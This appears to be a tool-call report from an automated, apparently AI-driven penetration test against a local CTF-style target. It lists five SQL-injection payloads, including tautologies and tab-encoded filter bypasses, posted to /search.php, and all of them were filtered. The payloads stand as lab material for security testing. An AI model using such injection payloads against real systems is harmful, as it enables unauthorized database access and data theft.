# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: search_post_numeric_sqli_bypas
- **Call ID**: 3EOofgi3mmJrKGL3pfqyDYPGK7R

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
body: |-
    username=1 or 1=1
    username=1%09or%091=1
    username=admin'%09or%09'1'='1
    username=1'||(select 1)
    username=1 and 1=1
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: 77-77
https: auto
keyword: flag
max-body-size: 4096
method: POST
paths: |-
    /search.php
    /search.php
    /search.php
    /search.php
    /search.php
redirect-times: 3
regexp-match: (?i)(flag|welcome|success|dashboard|beta|admin|error|syntax|filtered)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] === Batch Request Summary ===
[info] Total: 5, Success: 0, Filtered: 5, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2854859812.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 0
Filtered: 5
Errors: 0


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
